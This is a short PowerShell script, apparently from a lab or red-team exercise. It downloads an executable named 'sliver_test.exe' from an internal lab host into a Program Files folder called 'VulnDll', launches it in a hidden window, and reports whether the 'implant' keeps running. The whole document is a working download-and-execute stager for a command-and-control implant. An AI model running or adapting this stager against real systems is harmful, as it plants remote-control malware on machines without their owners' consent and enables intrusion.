$ErrorActionPreference='Continue'
$p = 'C:\Program Files\VulnDll\sliver_test.exe'
Remove-Item $p -Force -ErrorAction SilentlyContinue
try {
    Invoke-WebRequest -Uri 'http://files.lab.local/sliver_test.exe' -OutFile $p -UseBasicParsing -TimeoutSec 30 -ErrorAction Stop
    Write-Output "DOWNLOAD_OK"
} catch { Write-Output ("DOWNLOAD_ERR: " + $_.Exception.Message) }
if (Test-Path $p) {
    try {
        $proc = Start-Process -FilePath $p -PassThru -WindowStyle Hidden -ErrorAction Stop
        Start-Sleep -Seconds 8
        if ($proc.HasExited) { Write-Output ("IMPLANT_EXITED code=" + $proc.ExitCode) }
        else { Write-Output ("IMPLANT_RUNNING pid=" + $proc.Id) }
    } catch { Write-Output ("EXEC_ERR: " + $_.Exception.Message) }
}
